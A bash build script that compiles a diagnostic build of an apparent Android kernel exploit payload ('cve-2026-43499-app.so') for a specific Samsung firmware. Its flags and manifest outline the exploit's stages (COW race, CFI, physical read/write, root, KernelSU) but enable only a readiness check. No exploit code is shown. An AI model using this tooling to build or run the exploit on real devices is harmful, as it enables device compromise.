#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/../.."
export ANDROID_NDK_HOME="${ANDROID_NDK_HOME:-/home/mick/tools/android-ndk-r27c}"

outdir=build/cow-only-coordinated-cpu6-affinity-20261213
artifact="$outdir/cve-2026-43499-app.so"

flags=(
  -DRMG_DIAG_READINESS_ROUTE_ATTEMPTS=1
  -DRMG_DIAG_COW_ONLY=1
  -DRMG_DIAG_PI_PROBE_ONLY=0
  -DRMG_DIAG_UCLAMP_TRIGGER_ONLY=0
  -DRMG_DIAG_CFI_ONLY=0
  -DRMG_DIAG_CFI_PHYSRW_PROOF_ONLY=0
  -DRMG_DIAG_PIPE_AFTER_CFI=0
  -DRMG_DIAG_PIPE_AFTER_CFI_CONTINUE=0
  -DRMG_DIAG_PIPE_PHYSRW_ONLY=0
  -DRMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL=0
  -DRMG_DIAG_CFI_POINTER_READBACK_ONLY=0
  -DRMG_DIAG_CFI_FOPS_READBACK_STOP=0
  -DRMG_DIAG_CFI_FOPS_PREWRITE_READBACK=0
  -DRMG_DIAG_FOPS_READBACK_ONLY=0
  -DRMG_DIAG_COW_TRACE=1
  -DRMG_DIAG_PASSIVE_COW_OBSERVER=1
  -DRMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL=0
  -DRMG_DIAG_COW_PTE_MB=512
  -DRMG_DIAG_DURABLE_LOG=1
  -DRMG_DIAG_MM_SCAN_OCCUPANCY_TRACE=1
  -DRMG_DIAG_MM_SCAN_GROUP_OCCUPANCY_TRACE=1
  -DCONTROLLED_RECLAIM_SCAN_MAX=192
  -DRMG_DIAG_CONTROLLED_MM_TIMING_TRACE=1
  -DRMG_DIAG_PI_FUTEX_CALL_TRACE=1
  -DRMG_DIAG_PI_DYNAMIC_BIG_ROLES=0
  -DRMG_DIAG_PI_STRICT_PLACEMENT=0
  -DRMG_PI_DYNAMIC_ROLE_PLACEMENT=0
  -DRMG_DIAG_COW_WAITER_CPU=0
  -DRMG_DIAG_COW_HELPER_CPU=5
  -DRMG_DIAG_COW_CONSUMER_CPU=6
  -DRMG_DIAG_COW_OBSERVER_CPU=0
  -DRMG_PI_ROUTE_WAITER_CPU=0
  -DRMG_PI_ROUTE_HELPER_CPU=5
  -DRMG_PI_ROUTE_CONSUMER_CPU=6
  -DRMG_DIAG_CONSUMER_CORE=6
  -DRMG_DIAG_COW_CONSUMER_AFFINITY=1
  -DRMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE=1
  -DRMG_DIAG_COW_HELPER_AFFINITY_TRACE=1
  -DRMG_DIAG_COW_CONSUMER_STATE_TRACE=0
  -DRMG_DIAG_COW_ACTIVE_WCHAN_TRACE=0
  -DRMG_DIAG_COW_ACTIVE_WCHAN_SPARSE=0
  -DRMG_DIAG_COW_PER_SAMPLE_TRACE=0
  -DRMG_DIAG_COW_SEND_TRACE=0
  -DRMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY=0
  -DRMG_DIAG_COW_ISOLATE_TRACE=0
  -DRMG_DIAG_USE_CUSTOM_ROOT_HELPER=0
)

printf '%s\n' "${flags[@]}" > "$outdir/build-flags.txt"
{
  printf '%s\n' \
    "Profile: one-attempt COW readiness diagnostic; stops before CFI, pipe, physical read/write, root, and KernelSU loading" \
    "CPU roles: waiter=0 and observer=0; consumer prefers CPU6 and publishes its verified live CPU so the passive helper selector avoids a collision" \
    "Consumer fallback: highest allowed non-colliding CPU; with waiter=0, helper=5, observer=0, mask 0x3f selects CPU4; mask 0x6f prefers CPU6" \
    "Helper trace: records post-pin effective affinity mask, mask population, current CPU, and verification result in kernel and durable logs" \
    "Attempt limits: one preload-supervisor attempt and one readiness route" \
    "Toolchain: Android NDK r27c; build-only, not imported or run on the phone"
} > "$outdir/build-manifest.txt"

make -B TARGET=r9q-G990BXXSLIZH2 OUTDIR="$outdir" \
  TARGET_CFLAGS="${flags[*]}" "$artifact" 2>&1 | tee "$outdir/compile-app.log"
stat -c 'App payload size: %s bytes' "$artifact" >> "$outdir/build-manifest.txt"
sha256sum "$artifact" | awk '{print "App payload SHA-256: " $1}' \
  >> "$outdir/build-manifest.txt"
file "$artifact" >> "$outdir/build-manifest.txt"